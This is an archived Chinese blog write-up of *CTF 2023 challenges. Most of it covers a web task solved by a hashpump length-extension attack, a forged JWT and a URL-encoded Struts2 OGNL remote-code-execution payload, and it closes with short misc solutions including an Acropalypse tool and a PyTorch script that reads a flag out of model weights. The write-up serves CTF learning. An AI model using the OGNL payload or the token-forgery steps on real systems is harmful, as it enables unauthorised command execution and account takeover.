---
title: '*CTF 2023'
author: fushuling
blog_name: fushulingのblog
blog_url: https://fushuling.com/
source_url: https://fushuling.com/index.php/2023/07/31/ctf-2023
published_at: '2023-07-31'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: 这比赛我全程摸鱼，唉，web就一道，misc全是什么深度学习、ai啥的，整不来。 WEB jwt2struts…
license: 版权归原作者所有
content_hash: sha256:6c57e708d2c2819a882f3c7d98d9e5e8b85ed8241b1930b9183d9b98c079e3d9
---

> **原文标题**：*CTF 2023
> **作者 / 博客**：fushuling（[fushulingのblog](https://fushuling.com/)）
> **原文链接**：<https://fushuling.com/index.php/2023/07/31/ctf-2023>
> **发布日期**：2023-07-31 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![](./images/01.webp)

这比赛我全程摸鱼，唉，web就一道，misc全是什么深度学习、ai啥的，整不来。

# WEB

## jwt2struts

查看注释有提示，访问http://140.210.223.216:55557/JWT_key.php

```
<?php
highlight_file(__FILE__);
include "./secret_key.php";
include "./salt.php";
//$salt = XXXXXXXXXXXXXX // the salt include 14 characters
//md5($salt."adminroot")=e6ccbf12de9d33ec27a5bcfb6a3293df
@$username = urldecode($_POST["username"]);
@$password = urldecode($_POST["password"]);
if (!empty($_COOKIE["digest"])) {
    if ($username === "admin" && $password != "root") {
         if ($_COOKIE["digest"] === md5($salt.$username.$password)) {
            die ("The secret_key is ". $secret_key);
        }
        else {
            die ("Your cookies don't match up! STOP HACKING THIS SITE.");
        }
    }
    else {
        die ("no no no");
    }
}
```

这里需要使用到hash拓展攻击，可以看看这一篇[从一个题目到hash扩展攻击](https://xz.aliyun.com/t/10602#toc-7)。大概就是说，对于md5($salt.$username.$password)，如果我们已知这个值，那么在不知道salt具体值但知道位数的情况下(不知道其实也可以慢慢爆破嘛)，我们可以通过某种计算得到`$salt.$username.$password.你添加的任意值`的md5的值。然后这里可以直接用工具：[hashpump](https://www.cnblogs.com/pcat/p/5478509.html)

```
hashpump -s 'e6ccbf12de9d33ec27a5bcfb6a3293df' --data 'adminroot' -a '1' -k 14
19abfee78b3aae275ec1c6b7661b5464
adminroot\x80\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xb8\x00\x00\x00\x00\x00\x00\x001
```

也就是说19abfee78b3aae275ec1c6b7661b5464其实就是`$salt."adminroot\x80\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\xb8\x00\x00\x00\x00\x00\x00\x001"`的md5值，所以我们就可以做到在$username === “admin” && $password != “root”的情况下$_COOKIE[“digest”] === md5($salt.$username.$password)了

传值的时候记得把\x换成%，不然服务器没法识别，算出来是其他的

![](./images/02.webp)

secret_key是sk-he00lctf3r，回到主页面伪造jwt

![](./images/03.webp)

```
eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJzdWIiOiJhZG1pbiIsImV4cCI6MjAwNjMwOTAzMH0.pK0zUVaY2xfcoLqA5pfDLP_Y72GJMua53zuOz_jQf-g
```

然后重定向到http://140.210.223.216:55557/admiiiiiiiiiiin/，网站名就叫do you know struct2?，所以s2即可

```
%27+%2B+%28%23_memberAccess%5B%22allowStaticMethodAccess%22%5D%3Dtrue%2C%23foo%3Dnew+java.lang.Boolean%28%22false%22%29+%2C%23context%5B%22xwork.MethodAccessor.denyMethodExecution%22%5D%3D%23foo%2C%40org.apache.commons.io.IOUtils%40toString%28%40java.lang.Runtime%40getRuntime%28%29.exec%28%27env%27%29.getInputStream%28%29%29%29+%2B+%27
```

![](./images/04.webp)

******一共就出了这一道web题，难度还是偏简单了，适合放在新生赛上，放xctf上被打成签到题了

# MISC

## old language

[https://fonts2u.com/dovahkiin.font](https://fonts2u.com/dovahkiin.font查表多瓦金字体)，查表即可

## snippingTools

CVE-2023-21036，可以撤销截图

<https://github.com/frankthetank-music/Acropalypse-Multi-Tool>

![](./images/05.webp)

## Deadgame

开挂嗯打，打完就有flag

## MWM

因为直接提示flag的内容是可打印字符串，通过除以256转化为0到1的浮点数并直接替换了部分模型权重。flag内容的开头四个字符是’copy’，所以遍历所有层的参数然后统一乘以256，最后直接转换成一列，检查是否有”copy”字样

```
import torch
from functools import reduce

model = torch.load("./resnet_mwm_new.pth",map_location='cpu')
for name, param in model.named_parameters():
    wwww = (param.data * 256).round().to(torch.int32).reshape(1,-1).tolist()
    if "copy" in "".join([chr(abs(x)) for x in wwww[0]]):
        print("".join([chr(abs(x)) for x in wwww[0]]))
```

![](./images/06.png)
